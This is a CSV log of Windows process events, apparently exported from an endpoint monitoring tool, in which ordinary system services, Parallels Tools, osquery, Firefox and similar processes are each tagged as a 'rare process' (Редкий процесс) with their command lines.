2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,3060,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -s RmSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,1284,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p -s ShellHWDetection
2024-02-02T18:00:05.000+0300,SYSTEM,,,3108,,C:\Windows\System32\spoolsv.exe,"3,00",Редкий процесс,2,C:\Windows\System32\spoolsv.exe
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,3144,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k NetworkService -p -s LanmanWorkstation
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,3300,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNoNetwork -p -s DPS
2024-02-02T18:00:05.000+0300,SYSTEM,,,3348,,C:\Program Files\Parallels\Parallels Tools\Services\coherence.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Parallels\Parallels Tools\Services\coherence.exe"""
2024-02-02T18:00:05.000+0300,SYSTEM,,,3372,,C:\Program Files\osquery\osqueryd\osqueryd.exe,"3,00",Редкий процесс,2,"""C:\Program Files\osquery\osqueryd\osqueryd.exe"" --flagfile=""C:\Program Files\osquery\osquery.flags"""
2024-02-02T18:00:05.000+0300,SYSTEM,,,3384,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s LanmanServer
2024-02-02T18:00:05.000+0300,SYSTEM,,,3420,,C:\Program Files\Parallels\Parallels Tools\Services\prl_tools_service.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Parallels\Parallels Tools\Services\prl_tools_service.exe"""
2024-02-02T18:00:05.000+0300,SYSTEM,,,12664,,C:\Windows\System32\SearchProtocolHost.exe,"3,00",Редкий процесс,1,"""C:\Windows\System32\SearchProtocolHost.exe"" Global\UsGthrFltPipeMssGthrPipe4_ Global\UsGthrCtrlFltP... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,6020,,C:\Windows\System32\SecurityHealthSystray.exe,"3,00",Редкий процесс,2,"""C:\Windows\System32\SecurityHealthSystray.exe"" "
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,904,,C:\Windows\System32\WUDFHost.exe,"3,00",Редкий процесс,1,"""C:\Windows\System32\WUDFHost.exe"" -HostGUID:{193a1820-d9ac-4997-8c55-be817523f6aa} -IoEventPortName... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,8780,,C:\Windows\SystemApps\Microsoft.LockApp_cw5n1h2txyewy\LockApp.exe,"3,00",Редкий процесс,1,"""C:\Windows\SystemApps\Microsoft.LockApp_cw5n1h2txyewy\LockApp.exe"" -ServerName:WindowsDefaultLockScreen.AppX7y4nbzq37zn4ks9k7amqjywdat7d3j2z.mca"
2024-02-02T18:00:05.000+0300,johndoe,,,6608,,C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHo... [сокращено]"
2024-02-02T18:00:05.000+0300,SYSTEM,,,3520,,C:\Program Files\Parallels\Parallels Tools\Services\prl_tools.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Parallels\Parallels Tools\Services\prl_tools.exe"""
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2060,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s WinHttpAutoProxySvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,2116,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s UserManager
2024-02-02T18:00:05.000+0300,SYSTEM,,,2244,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s TabletInputService
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2444,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p -s EventLog
2024-02-02T18:00:05.000+0300,SYSTEM,,,2452,,C:\Windows\System32\XtaCache.exe,"3,00",Редкий процесс,2,C:\Windows\system32\XtaCache.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,2508,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k NetSvcs -p -s iphlpsvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2588,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s EventSystem
2024-02-02T18:00:05.000+0300,SYSTEM,,,2608,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s SysMain
2024-02-02T18:00:05.000+0300,SYSTEM,,,2636,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p -s Themes
2024-02-02T18:00:05.000+0300,SYSTEM,,,2744,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s SENS
2024-02-02T18:00:05.000+0300,SYSTEM,,,2776,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s AudioEndpointBuilder
2024-02-02T18:00:05.000+0300,johndoe,,,4216,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k UnistackSvcGroup -s CDPUserSvc
2024-02-02T18:00:05.000+0300,johndoe,,,5108,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k PenService -s PenService
2024-02-02T18:00:05.000+0300,johndoe,,,4248,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k UnistackSvcGroup -s WpnUserService
2024-02-02T18:00:05.000+0300,johndoe,,,4288,,C:\Windows\System32\sihost.exe,"3,00",Редкий процесс,2,sihost.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,1480,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s DsmSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1488,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s nsi
2024-02-02T18:00:05.000+0300,SYSTEM,,,1504,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p -s BDESVC
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1524,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p -s lmhosts
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1532,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -s W32Time
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,1668,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netprofm -p -s netprofm
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1676,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1684,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s Dhcp
2024-02-02T18:00:05.000+0300,SYSTEM,,,1764,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s NcbService
2024-02-02T18:00:05.000+0300,SYSTEM,,,1780,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1788,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s TimeBrokerSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,1972,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s ProfSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,1292,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s hidserv
2024-02-02T18:00:05.000+0300,SYSTEM,,,3464,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s winmgmt
2024-02-02T18:00:05.000+0300,SYSTEM,,,3492,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\dllhost.exe /Processid:{FDC091A7-C31C-4547-A245-4BE7CF2B92C1}
2024-02-02T18:00:05.000+0300,SYSTEM,,,3504,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s WpnService
2024-02-02T18:00:05.000+0300,SYSTEM,,,600,,C:\Windows\System32\wininit.exe,"3,00",Редкий процесс,2,wininit.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,520,,C:\Windows\System32\csrss.exe,"3,00",Редкий процесс,2,"%SystemRoot%\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On Sub... [сокращено]"
2024-02-02T18:00:05.000+0300,SYSTEM,,,600,,C:\Windows\System32\wininit.exe,"3,00",Редкий процесс,2,wininit.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,756,,C:\Windows\System32\lsass.exe,"3,00",Редкий процесс,2,C:\Windows\system32\lsass.exe
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,904,,C:\Windows\System32\WUDFHost.exe,"3,00",Редкий процесс,1,"""C:\Windows\System32\WUDFHost.exe"" -HostGUID:{193a1820-d9ac-4997-8c55-be817523f6aa} -IoEventPortName... [сокращено]"
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,996,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k RPCSS -p
2024-02-02T18:00:05.000+0300,SYSTEM,,,432,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k DcomLaunch -p -s LSM
2024-02-02T18:00:05.000+0300,,,,1032,,C:\Windows\System32\dwm.exe,"3,00",Редкий процесс,2,"""dwm.exe"""
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1164,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s FontCache
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1200,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNoNetwork -p
2024-02-02T18:00:05.000+0300,SYSTEM,,,7980,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s lfsvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,3164,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s winmgmt
2024-02-02T18:00:05.000+0300,SYSTEM,,,5716,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k osprivacy -p -s camsvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,2864,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k appmodel -p -s StateRepository
2024-02-02T18:00:05.000+0300,SYSTEM,,,2944,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p -s EapHost
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1468,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s DispBrokerDesktopSvc
2024-02-02T18:00:05.000+0300,johndoe,,,4744,,C:\Windows\System32\sihost.exe,"3,00",Редкий процесс,2,sihost.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,520,,C:\Windows\System32\csrss.exe,"3,00",Редкий процесс,2,"%SystemRoot%\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On Sub... [сокращено]"
2024-02-02T18:00:05.000+0300,SYSTEM,,,968,,C:\Windows\CCM\CcmExec.exe,"3,00",Редкий процесс,2,C:\Windows\CCM\CcmExec.exe
2024-02-02T18:00:05.000+0300,johndoe,,,672,,C:\Windows\explorer.exe,"3,00",Редкий процесс,2,C:\Windows\Explorer.EXE
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,3732,,C:\Windows\System32\msdtc.exe,"3,00",Редкий процесс,2,C:\Windows\System32\msdtc.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,2432,,C:\Windows\System32\spoolsv.exe,"3,00",Редкий процесс,2,C:\Windows\System32\spoolsv.exe
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,7136,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalService -p -s LicenseManager
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2148,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p -s EventLog
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,9868,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p -s lmhosts
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,9544,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p -s wscsvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,4456,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -s RmSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2980,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNoNetwork -p -s DPS
2024-02-02T18:00:05.000+0300,SYSTEM,,,2380,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s AudioEndpointBuilder
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1288,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNoNetworkFirewall -p
2024-02-02T18:00:05.000+0300,johndoe,,,912,,C:\Windows\System32\taskhostw.exe,"3,00",Редкий процесс,2,taskhostw.exe
2024-02-02T18:00:05.000+0300,johndoe,,,1480,,C:\Windows\System32\taskhostw.exe,"3,00",Редкий процесс,2,taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA119A75E}
2024-02-02T18:00:05.000+0300,SYSTEM,,,780,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s WdiSystemHost
2024-02-02T18:00:05.000+0300,SYSTEM,,,2476,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k NetSvcs -p -s iphlpsvc
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,9688,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k NetworkService -p -s DoSvc
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,2516,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k NetworkService -p -s LanmanWorkstation
2024-02-02T18:00:05.000+0300,johndoe,,,7452,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\System32\svchost.exe -k UnistackSvcGroup
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,1372,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netprofm -p -s netprofm
2024-02-02T18:00:05.000+0300,SYSTEM,,,9500,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p
2024-02-02T18:00:05.000+0300,johndoe,,,4776,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k PenService -s PenService
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,428,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k RPCSS -p
2024-02-02T18:00:05.000+0300,johndoe,,,6224,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k UdkSvcGroup -s UdkUserSvc
2024-02-02T18:00:05.000+0300,johndoe,,,4768,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k UnistackSvcGroup -s CDPUserSvc
2024-02-02T18:00:05.000+0300,johndoe,,,4280,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k UnistackSvcGroup -s WpnUserService
2024-02-02T18:00:05.000+0300,SYSTEM,,,12356,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\system32\svchost.exe -k WbioSvcGroup -s WbioSrvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,2848,,C:\Windows\UUS\arm64\MoUsoCoreWorker.exe,"3,00",Редкий процесс,2,C:\Windows\uus\ARM64\MoUsoCoreWorker.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,3252,,C:\Program Files\Parallels\Parallels Tools\Services\coherence.exe,"3,00",Редкий процесс,2,coherence.exe agent
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,3892,,C:\Windows\System32\dasHost.exe,"3,00",Редкий процесс,1,dashost.exe {5bfabd2c-e3b9-4036-be56c6ca386a9714}
2024-02-02T18:00:05.000+0300,SYSTEM,,,1636,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s ProfSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,2356,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s SENS
2024-02-02T18:00:05.000+0300,SYSTEM,,,1344,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule
2024-02-02T18:00:05.000+0300,SYSTEM,,,924,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s TokenBroker
2024-02-02T18:00:05.000+0300,SYSTEM,,,1880,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s UserManager
2024-02-02T18:00:05.000+0300,SYSTEM,,,8552,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s UsoSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,3196,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s WpnService
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1356,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1364,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s Dhcp
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,12316,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s NgcCtnrSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1456,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s TimeBrokerSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1772,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s WinHttpAutoProxySvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2960,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNoNetwork -p
2024-02-02T18:00:05.000+0300,SYSTEM,,,1448,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s NcbService
2024-02-02T18:00:05.000+0300,SYSTEM,,,10144,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s StorSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,1976,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s TabletInputService
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2252,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s EventSystem
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2388,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s FontCache
2024-02-02T18:00:05.000+0300,SYSTEM,,,2236,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s SysMain
2024-02-02T18:00:05.000+0300,SYSTEM,,,2800,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s dot3svc
2024-02-02T18:00:05.000+0300,SYSTEM,,,1736,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s hidserv
2024-02-02T18:00:05.000+0300,SYSTEM,,,6112,,C:\Windows\System32\SearchIndexer.exe,"3,00",Редкий процесс,2,C:\Windows\system32\SearchIndexer.exe /Embedding
2024-02-02T18:00:05.000+0300,SYSTEM,,,1828,,C:\Windows\System32\SecurityHealthService.exe,"3,00",Редкий процесс,2,C:\Windows\system32\SecurityHealthService.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,2140,,C:\Windows\System32\XtaCache.exe,"3,00",Редкий процесс,2,C:\Windows\system32\XtaCache.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,3412,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\dllhost.exe /Processid:{02D4B3F1-FD88-11D1-960D-00805FC79235}
2024-02-02T18:00:05.000+0300,SYSTEM,,,3084,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\dllhost.exe /Processid:{FDC091A7-C31C-4547-A245-4BE7CF2B92C1}
2024-02-02T18:00:05.000+0300,SYSTEM,,,764,,C:\Windows\System32\lsass.exe,"3,00",Редкий процесс,2,C:\Windows\system32\lsass.exe
2024-02-02T18:00:05.000+0300,johndoe,,,5896,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k ClipboardSvcGroup -p -s cbdhsvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,472,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k DcomLaunch -p -s LSM
2024-02-02T18:00:05.000+0300,SYSTEM,,,2596,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k appmodel -p -s StateRepository
2024-02-02T18:00:05.000+0300,SYSTEM,,,5660,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s Appinfo
2024-02-02T18:00:05.000+0300,SYSTEM,,,3136,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s LanmanServer
2024-02-02T18:00:05.000+0300,johndoe,,,9220,,C:\Windows\System32\ApplicationFrameHost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\ApplicationFrameHost.exe -Embedding
2024-02-02T18:00:05.000+0300,johndoe,,,11504,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\system32\svchost.exe -k UnistackSvcGroup
2024-02-02T18:00:05.000+0300,johndoe,,,1540,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=9892 -childID 16 -isForBrowser... [сокращено]"
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,4284,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k NetworkService -p -s DoSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,2000,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalServiceNoNetworkFirewall -p
2024-02-02T18:00:05.000+0300,SYSTEM,,,3596,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s DeviceAssociationService
2024-02-02T18:00:05.000+0300,SYSTEM,,,9108,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s DisplayEnhancementService
2024-02-02T18:00:05.000+0300,johndoe,,,6456,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\DllHost.exe /Processid:{973D20D7-562D-44B9-B70B-5A0F49CCDF3F}
2024-02-02T18:00:05.000+0300,johndoe,,,4712,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\DllHost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}
2024-02-02T18:00:05.000+0300,johndoe,,,9100,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s NPSMSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1212,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s nsi
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1236,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -s W32Time
2024-02-02T18:00:05.000+0300,SYSTEM,,,1140,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p -s BDESVC
2024-02-02T18:00:05.000+0300,SYSTEM,,,2696,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p -s EapHost
2024-02-02T18:00:05.000+0300,SYSTEM,,,2832,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p -s ShellHWDetection
2024-02-02T18:00:05.000+0300,SYSTEM,,,2244,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p -s Themes
2024-02-02T18:00:05.000+0300,SYSTEM,,,5312,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\System32\svchost.exe -k swprv
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1172,,C:\Windows\System32\audiodg.exe,"3,00",Редкий процесс,1,C:\Windows\system32\AUDIODG.EXE 0x000000000000044C
,,,,,,,,,,
2024-02-02T18:05:04.000+0300,SYSTEM,,,11956,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k wusvcs -p -s WaaSMedicSvc
2024-02-02T18:05:04.000+0300,johndoe,,,9568,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=6096 -childID 3 -isForBrowser ... [сокращено]"
2024-02-02T18:05:04.000+0300,SYSTEM,,,5340,,C:\Windows\System32\msiexec.exe,"3,00",Редкий процесс,2,C:\Windows\system32\msiexec.exe /V
2024-02-02T18:05:04.000+0300,NETWORK SERVICE,,,612,,C:\Windows\System32\sppsvc.exe,"3,00",Редкий процесс,2,C:\Windows\system32\sppsvc.exe
